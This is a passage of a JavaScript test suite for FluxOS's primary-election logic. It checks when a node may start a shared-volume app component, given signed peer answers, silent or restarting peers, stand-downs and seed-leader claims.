      peerSigns(['fluxsomethingelse']);

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      sinon.assert.calledWith(
        peerIdentityService.askSigned,
        '192.168.1.90:16127',
        '/apps/heldcomponents',
        peerIdentityService.AnswerPurpose.HELD_COMPONENTS,
      );
    });

    it('does not start at index 0 when the peer signs that it holds the component', async () => {
      const appName = 'signedheldapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSigns([`flux${appName}`]);

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'is held on peer node')).to.have.lengthOf(1);
    });

    it('does not start at index 0 on a signed answer that does not list what the peer holds', async () => {
      const appName = 'signedunlistedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSigns(undefined);

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'signed an answer that does not list what it holds')).to.have.lengthOf(1);
    });

    // A peer that has proven who it is signs every answer, so a reply from its
    // address that is not signed came from somewhere else - however recently this
    // node proved who is at that address.
    it('does not start at index 0 on a reply that does not prove it came from a peer that can prove itself', async () => {
      const appName = 'unprovenpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerIdentityService.askSigned.withArgs('192.168.1.90:16127').resolves({
        verdict: peerIdentityService.IdentityVerdict.UNVERIFIABLE, status: 404, data: null, mayReadUnsigned: false,
      });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: ['fluxsomethingelse'] }));

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'does not prove it came from that node')).to.have.lengthOf(1);
      const peerQueries = axiosGetStub.getCalls().map((call) => call.args[0])
        .filter((url) => /192\.168\.1\.90:16127\/apps\/(heldcomponents|listrunningapps)/.test(url));
      expect(peerQueries, 'nothing is read unsigned from it').to.deep.equal([]);
    });

    it('judges a peer that did not reply to the signed question by its silence', async () => {
      const appName = 'silentsignedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerIdentityService.askSigned.withArgs('192.168.1.90:16127').resolves({
        verdict: peerIdentityService.IdentityVerdict.UNREACHABLE, reason: 'connect ECONNREFUSED',
      });
      peerSyncthingSays('192.168.1.90:16127', 'valid');

      await runPass();

      expect(linesMatching(logInfo, 'still holds a live connection to it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('does not re-elect a component this node stood down to hand its app back', async () => {
      // THE MECHANISM. Without this exclusion the election undoes the stand-down
      // within one cycle and every cycle after it: the component is not running
      // here, this node's own stale primary record is cleared, no peer has taken
      // it up yet, and the index-0 branch starts it straight back. The node then
      // never leaves and the app is restarted every 30s forever.
      //
      // Stood down through the real give-up pass rather than by reaching into
      // module state, so the two halves are proven to agree on the identifier.
      const appName = 'standdownapp';
      const componentName = 'server';
      const identifier = `${componentName}_${appName}`;
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);

      const generalService = require('../../ZelBack/src/services/generalService');
      const appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      const evacuationSafety = require('../../ZelBack/src/services/appLifecycle/appEvacuationSafety');
      const residentialNodeDosService = require('../../ZelBack/src/services/residentialNodeDosService');
      const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
      const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');

      sinon.stub(generalService, 'checkSynced').resolves(true);
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves({ name: appName, version: 8 });
      sinon.stub(appQueryService, 'listRunningApps').resolves({ status: 'success', data: [{ Names: [`/flux${identifier}`] }] });
      sinon.stub(residentialNodeDosService, 'isEvacuating').returns(true);
      sinon.stub(residentialNodeDosService, 'mayEvacuateApp').returns({ ok: true, reason: 'ready' });
      sinon.stub(registryManager, 'signedHoldersOf').resolves([]);
      sinon.stub(residentialNodeDosService, 'noteEvacuated');
      sinon.stub(evacuationSafety, 'canSafelyRemoveApp').resolves({
        safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop the component first', standDown: [identifier],
      });
      const stopStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait').resolves(true);
      dockerActualStub.resolves({ reachable: true, indeterminate: false, running: false });
      sinon.stub(dbHelper, 'findInDatabase').resolves([{ name: appName, instances: 3 }]);
      // The give-up pass runs before electionFixture arms this, and a pass that
      // cannot learn its own address returns before it reaches the safety gate.
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');
      registryManagerStub.resolves([{ name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' }]);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      sinon.assert.calledWith(stopStub, identifier);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);

      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, [], { componentName });
      serviceHelperStub.resolves({ data: [] });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();

      expect(linesMatching(logInfo, 'standing down to be handed back')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    // A stand-down whose stop is not confirmed leaves the node a candidate: it still
    // runs the component, and excluding it would leave the app with no electable holder.
    it('keeps a component whose stand-down was not confirmed stopped in the election', async () => {
      const appName = 'unconfirmedstandownapp';
      const componentName = 'server';
      const identifier = `${componentName}_${appName}`;
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);

      const generalService = require('../../ZelBack/src/services/generalService');
      const appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      const evacuationSafety = require('../../ZelBack/src/services/appLifecycle/appEvacuationSafety');
      const residentialNodeDosService = require('../../ZelBack/src/services/residentialNodeDosService');
      const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
      const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');

      sinon.stub(generalService, 'checkSynced').resolves(true);
      sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves({ name: appName, version: 8 });
      sinon.stub(appQueryService, 'listRunningApps').resolves({ status: 'success', data: [{ Names: [`/flux${identifier}`] }] });
      sinon.stub(residentialNodeDosService, 'isEvacuating').returns(true);
      sinon.stub(residentialNodeDosService, 'mayEvacuateApp').returns({ ok: true, reason: 'ready' });
      sinon.stub(registryManager, 'signedHoldersOf').resolves([]);
      sinon.stub(residentialNodeDosService, 'noteEvacuated');
      sinon.stub(evacuationSafety, 'canSafelyRemoveApp').resolves({
        safe: false, code: 'STAND_DOWN_REQUIRED', reason: 'stop the component first', standDown: [identifier],
      });
      const stopStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait').resolves(true);
      dockerActualStub.resolves({ reachable: true, indeterminate: false, running: true });
      sinon.stub(dbHelper, 'findInDatabase').resolves([{ name: appName, instances: 3 }]);
      // The give-up pass runs before electionFixture arms this, and a pass that
      // cannot learn its own address returns before it reaches the safety gate.
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');
      registryManagerStub.resolves([{ name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' }]);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      sinon.assert.calledWith(stopStub, identifier);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);

      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, [], { componentName });
      serviceHelperStub.resolves({ data: [] });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();

      expect(linesMatching(logInfo, 'standing down to be handed back')).to.have.lengthOf(0);
    });

    it('seeds a confirmed leader even when a stagger was already scheduled for it', async () => {
      // The election runs on its own cadence and the state machine confirms the
      // leader on another, so a pass can schedule the stagger before the leadership
      // is known. A seed that then defers to that schedule waits index*3min on peers
      // that cannot become ready, which is the wait the claim exists to skip.
      const appName = 'seedafterscheduleapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const cache = new Map([[`flux${appName}`, { restarted: true }]]);
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:02:30.000Z', receiveOnlyCache: cache },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      // pass one: not yet the confirmed leader, so the stagger gets scheduled
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      // pass two: leadership confirmed. The pending schedule must not hold it back.
      logInfo.resetHistory();
      cache.get(`flux${appName}`).designatedLeader = true;
      await runPass();

      expect(linesMatching(logInfo, 'seeds without the index stagger')).to.have.lengthOf(1);
    });

    it('does not start when a peer has committed to the component but has no container yet', async () => {
      // The masterSlave primary path fixes ownership on the persistent data before
      // it starts anything, so a committed peer legitimately has no container for
      // that whole window. Asked only for containers it answers "free", and this
      // node starts a second writer on the shared volume.
      const appName = 'peerclaimedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      // holds the component, runs no containers at all
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`], running: [] }));

      await runPass();

      expect(linesMatching(logInfo, 'is held on peer node')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('falls back to the running-container check against a peer that cannot answer heldcomponents', async () => {
      // The fleet is mixed for the length of a rollout. A peer that cannot serve the
      // endpoint must be asked the old way; reading its 404 as "holds nothing" is
      // the same second-writer start, arrived at from the other direction.
      const appName = 'peeroldapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: null, running: [{ Names: [`/flux${appName}`] }] }));

      await runPass();

      expect(linesMatching(logInfo, 'is running on peer node')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts over an operator-stopped peer that is too old to say so - the rollout window, pinned deliberately', async () => {
      // THIS IS THE LIMITATION, NOT THE BEHAVIOUR WE WANT. It is asserted so that
      // it cannot be changed by accident, and so the next person to touch the
      // fall-through has to decide about it rather than discover it.
      //
      // /apps/heldcomponents landed on development; the released line does not
      // have it, and is 356 commits behind. A released node CAN hold the durable
      // operator-stop lock and DOES honour it - it simply has no route with which
      // to report it, so it answers 404.
      //
      // A 404 is a peer answering the old way, so the probe falls through to the
      // container list. The owner's container is stopped, so it is not in that
      // list, and this node reads the component as free and starts it: a second
      // writer on the shared volume while its owner edits files on the first.
      //
      // There is nothing better to ask - a peer cannot answer a question its code
      // does not contain, and reading the 404 as "holds nothing" would be the same
      // start reached from the other direction. The hole closes only when the last
      // node upgrades (~4h per release), and the harness cannot reproduce it:
      // createTestEnv's legacyNodes toggles ArcaneOS vs legacy, i.e. the platform,
      // not the FluxOS version.
      //
      // The test above covers the 404 fall-through only for a peer that IS running
      // the component, where the container list happens to give the right answer.
      // This is the case where it does not.
      const appName = 'peeroldstoppedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      axiosGetStub.resetBehavior();
      // 404 to heldcomponents, and an empty container list - which is exactly what
      // a released node whose owner has stopped this component looks like.
      axiosGetStub.callsFake(peerAnswers({ held: null, running: [] }));

      await runPass();

      expect(
        linesMatching(logInfo, 'starting docker component'),
        'the rollout exposure changed - a released peer holding the lock is now being ruled out, or the fall-through moved',
      ).to.have.lengthOf(1);
    });

    it('will not start against a peer whose held-components answer is an in-band error', async () => {
      // FluxOS reports failures inside a 200, so a peer that HAS the endpoint and
      // could not serve it looks, by shape alone, like a peer too old to have it -
      // and the old-peer path falls back to the container list.
      // That fallback cannot see the durable stop lock at all. So a peer whose lock
      // store is unreadable would report an owner-stopped primary as free, and this
      // node would elect itself onto the volume that owner is working on. The
      // container list here says free, and the pass must still refuse.
      const appName = 'peerunreadableapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake((url) => (url.includes('/apps/heldcomponents')
        ? Promise.resolve({ data: { status: 'error', data: { name: 'Error', message: 'no primary available' } } })
        : Promise.resolve({ data: { data: [] } })));

      await runPass();

      expect(linesMatching(logInfo, 'could not answer what it holds')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    // The election runs every masterSlaveIntervalMs and a promotion waits on the
    // folder, so a pass can come round before the last one's promotion has ended.
    it('begins no second start while the last pass\'s promotion is in progress', async () => {
      const appName = 'secondpassapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const setRunning = sinon.stub(appReconciler, 'setRunningUnlessOperatorStopped').resolves(true);
      const count = sinon.stub(fluxEventBus, 'count');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      syncthingServiceStub.resolves([{ id: `flux${appName}`, path: `${appsFolder}flux${appName}`, type: 'receiveonly' }]);
      let sent;
      const sending = new Promise((resolve) => { sent = resolve; });
      const adjust = sinon.stub(syncthingService, 'adjustConfigFolders').callsFake(async () => {
        await sending;
        return { status: 'success' };
      });
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();
      expect(primaryRole.inTransition(appName), 'fixture: the first pass did not begin a promotion').to.equal('promoting');
      await runPass();

      expect(count.withArgs('masterSlave:decision', appName, 'started').callCount, 'a second start began').to.equal(1);
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'startInFlight');
      sent();
      await primaryRole.whenSettled(appName);
      sinon.assert.calledOnce(adjust);
      expect(setRunning.withArgs(appName).callCount).to.equal(1);
    });

    it('holds the component from the moment it commits until the reconciler is asked to run it', async () => {
      // The hold has to cover the time before the folder sends, or a peer asking "is
      // anyone running this?" hears no from a node that has already committed.
      const appName = 'holdlifecycleapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const setRunning = sinon.stub(appReconciler, 'setRunningUnlessOperatorStopped').resolves(true);
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      syncthingServiceStub.resolves([{ id: `flux${appName}`, path: `${appsFolder}flux${appName}`, type: 'receiveonly' }]);
      let sent;
      const sending = new Promise((resolve) => { sent = resolve; });
      sinon.stub(syncthingService, 'adjustConfigFolders').callsFake(async () => {
        await sending;
        return { status: 'success' };
      });
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] })); // nobody holds it - we start

      await runPass();

      expect(primaryRoleChanges.promotingIdentifiers(), 'not held while its folder has not sent').to.include(appName);
      sinon.assert.neverCalledWith(setRunning, appName);

      sent();
      await primaryRole.whenSettled(appName);

      expect(primaryRoleChanges.promotingIdentifiers()).to.not.include(appName);
      sinon.assert.calledWith(setRunning, appName);
    });

    it('does not mistake a longer-named app on a peer for this component', async () => {
      // The peer runs `<app>1`, a different app whose name merely starts the same
      // way - simplexsmp against simplexsmp1 on the live network. A substring test
      // reads that as this component being live and declines to start, forever.
      const appName = 'prefixapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      axiosGetStub.resetBehavior();
      // answered the OLD way, so the whole-name comparison is what is under test
      axiosGetStub.callsFake(peerAnswers({ running: [{ Names: [`/flux${appName}1`] }] }));

      await runPass();

      expect(linesMatching(logInfo, 'a peer is already running it')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    it('probes every peer, above it in the order too, before a designated leader leaves the stagger', async () => {
      // FDM's registration lag means nothing but a probe reports a peer that has
      // just started as live, wherever it sits in the order. Starting without
      // asking it puts a second writer on the syncthing-shared volume.
      const appName = 'seedjumpapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const cache = new Map([[`flux${appName}`, { restarted: true, designatedLeader: true }]]);
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127', '192.168.1.92:16127'],
        { selfRunningSince: '2026-01-01T00:02:30.000Z', receiveOnlyCache: cache },
      );
      serviceHelperStub.resolves(fdmNoPrimary()); // FDM: no primary registered yet

      // Order: .90 (00:01), .91 (00:02), this node (00:02:30), .92 (00:03). Only
      // .92 - the peer above us - is running it.
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(async (url) => (url.includes('192.168.1.92')
        ? peerAnswers({ held: [`flux${appName}`] })(url)
        : peerAnswers({ held: [] })(url)));

      await runPass();

      expect(linesMatching(logInfo, 'a peer is already running it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('spends the seed claim on the pass that uses it, so it cannot outlive genesis', async () => {
      // designatedLeader describes genesis, and the state machine stops
      // republishing it the moment the folder goes sendreceive - manageFolderSyncState
      // returns on its already-syncing branch and never reaches the election again,
      // so nothing retracts a claim left standing. This node would then skip the
      // stagger on every later primary loss, for the life of the process.
      const appName = 'seedspentapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const appId = `flux${appName}`;
      const cache = new Map([[appId, { restarted: true, designatedLeader: true }]]);
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:02:30.000Z', receiveOnlyCache: cache },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.resolves({ data: { data: [] } }); // no peer is running it

      await runPass();

      expect(linesMatching(logInfo, 'seeds without the index stagger')).to.have.lengthOf(1);
      expect(cache.get(appId).designatedLeader).to.equal(false);

      // and the next pass is an ordinary staggered candidate again
      logInfo.resetHistory();
      await runPass();

      expect(linesMatching(logInfo, 'seeds without the index stagger')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);
    });

    // The operation takes the app while the pass is asking the other holders: the pass
    // began before it, and reaches its start after.
    it('keeps the seed claim when an operation has taken the app since the pass began, and seeds once the app is let go', async () => {
      const appName = 'seedheldapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const count = sinon.spy(fluxEventBus, 'count');
      const appId = `flux${appName}`;
      const cache = new Map([[appId, { restarted: true, designatedLeader: true }]]);
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:02:30.000Z', receiveOnlyCache: cache },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      let token = null;
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(async () => {
        token = token ?? operationRegistry.acquire(appName, 'redeploy', 'test');
        return { data: { data: [] } };
      });

      await runPass();

      expect(token, 'fixture: the redeploy took the app during the pass').to.not.equal(null);
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'startHeldForOperation');
      expect(primaryRole.inTransition(appName), 'a promotion began on the held app').to.equal(null);
      expect(linesMatching(logInfo, 'seeds without the index stagger')).to.have.lengthOf(0);
      expect(cache.get(appId).designatedLeader, 'the claim after a start the operation held off').to.equal(true);

      operationRegistry.release(appName, token);
      axiosGetStub.resetBehavior();
      axiosGetStub.resolves({ data: { data: [] } });
      await runPass();

      expect(linesMatching(logInfo, 'seeds without the index stagger')).to.have.lengthOf(1);
      expect(cache.get(appId).designatedLeader).to.equal(false);
    });

    it('probes every peer at once, so an unreachable fleet costs one timeout and not N', async () => {
      const appName = 'peerconcurrentapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const runPass = electionFixture(appName, [
        '192.168.1.90:16127', '192.168.1.91:16127', '192.168.1.92:16127',
      ]);
      serviceHelperStub.resolves(fdmNoPrimary());

      // Hold every probe open and release them only once all have been issued.
      // Probing one peer at a time cannot get past the first: its await never
      // settles, so the second request is never sent and the count stays at 1.
      // That is the shape being pinned - probed serially, an unreachable fleet
      // blocks the promotion for the SUM of its peers' timeouts, on a path that
      // re-runs every 30s until the component is actually running.
      const release = [];
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(() => new Promise((resolve) => { release.push(resolve); }));

      const pass = runPass();
      for (let tick = 0; tick < 50 && axiosGetStub.callCount < 3; tick += 1) {
        // eslint-disable-next-line no-await-in-loop
        await new Promise((resolve) => { setImmediate(resolve); });
      }

      expect(axiosGetStub.callCount).to.equal(3);

      release.forEach((resolve) => resolve({ data: { data: [] } }));
      await pass;
    });

    it('leaves a silent peer alone while this node\'s syncthing still holds a connection to it', async () => {
      // The FluxOS restart window. FluxOS and the container fail independently: the
      // peer's API is gone for tens of seconds while its syncthing and its container
      // carry on writing, so the silence is the strongest reason to suspect the peer
      // IS running the component. In-fleet, six seconds of it was enough to start a
      // second writer on the shared volume.
      const appName = 'restartingpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      // the peer answers nothing at all (the axios default), but its sync connection
      // to this node is open
      peerSyncthingSays('192.168.1.90:16127', 'valid');

      await runPass();

      expect(linesMatching(logInfo, 'still holds a live connection to it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('will not start beside a silent peer it cannot ask its own syncthing about', async () => {
      // The correlated restart: this node's own process cycled while the peer was
      // already down, so it never resolved the peer's device and has no view of it
      // either way. The node with the least knowledge must not be the one that
      // authorises a second writer - absence of evidence authorises nothing.
      const appName = 'unknownpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      // no device cached for the peer, and the peer answers nothing

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts once a silent peer\'s sync connection is gone and this node can still see the fleet', async () => {
      // The other direction, and the one that stops this becoming a stall: a peer
      // that is genuinely down loses its sync connection, and that IS evidence. The
      // start proceeds without waiting for the location record to expire.
      const appName = 'deadpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');

      await runPass();

      expect(linesMatching(logInfo, 'the app is free there')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    // A clean shutdown closes the connection too. The network gives a rebooting
    // node ABSENCE_GRACE_MS to come back before its locations expire, and a node
    // back within it keeps what it holds.
    it('will not start beside a silent peer that announced a shutdown and has not passed its expiry', async () => {
      const appName = 'rebootingpeerapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      shuttingDownNodesStub.resolves(['192.168.1.90:16127']);

      await runPass();

      expect(linesMatching(logInfo, 'it announced a shutdown and may still come back from it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts beside a silent peer when another node at its IP announced a shutdown', async () => {
      const appName = 'neighbourrebootingapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      shuttingDownNodesStub.resolves(['192.168.1.90:16137']);

      await runPass();

      expect(linesMatching(logInfo, 'the app is free there')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    it('will not start beside a silent peer when this node cannot read which nodes announced a shutdown', async () => {
      const appName = 'shutdownsunreadableapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      shuttingDownNodesStub.rejects(new Error('database unavailable'));

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('resolves a dead peer\'s device from this node\'s own syncthing when the cache never learned it', async () => {
      // The device cache is in memory and is filled by asking the PEER, so it is
      // empty for exactly the peer that matters: one that died while this node's own
      // process was restarting. Without the on-disk fallback this node would call
      // itself ignorant and hold the app down until the dead peer's location record
      // expired - up to the full broadcast lifetime, for a peer it had a perfectly
      // good local record of.
      const appName = 'diskdeviceapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      // nothing cached, but this node's syncthing still has the device configured
      // under the name the monitor gave it, and reports the connection closed
      syncthingDevicesStub.resolves([{ name: '192.168.1.90:16127', deviceID: 'DEVICE-DEAD-PEER' }]);
      syncthingCompletionStub.resolves({ remoteState: 'unknown' });
      syncthingDeviceStatsStub.resolves({ 'DEVICE-DEAD-PEER': { lastSeen: '2026-09-25T14:00:00Z' } });

      await runPass();

      expect(linesMatching(logInfo, 'the app is free there')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    // A node placed minutes ago may not have connected to anyone yet. A primary whose
    // FluxOS is restarting is silent for tens of seconds while its syncthing and its
    // container carry on, and a connection that was never up says nothing about it.
    it('will not start beside a silent peer its syncthing has never been connected to', async () => {
      const appName = 'neverseenapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown', { everConnected: false });

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    // A syncthing started paused disconnects every device itself, until the monitor
    // resumes them. The closed connection is this node's doing, not the peer's.
    it('will not start beside a silent peer whose device this node\'s syncthing has paused', async () => {
      const appName = 'pausedpeerapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingDevicesStub.resolves([{ name: '192.168.1.90:16127', deviceID: 'DEVICE-192.168.1.90:16127', paused: true }]);

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    // A syncthing that has just started has reconnected to nobody. A connection
    // that closed before it started says nothing about the peer now.
    it('will not start beside a silent peer whose connection closed before this node\'s syncthing started', async () => {
      const appName = 'restartedsyncthingapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
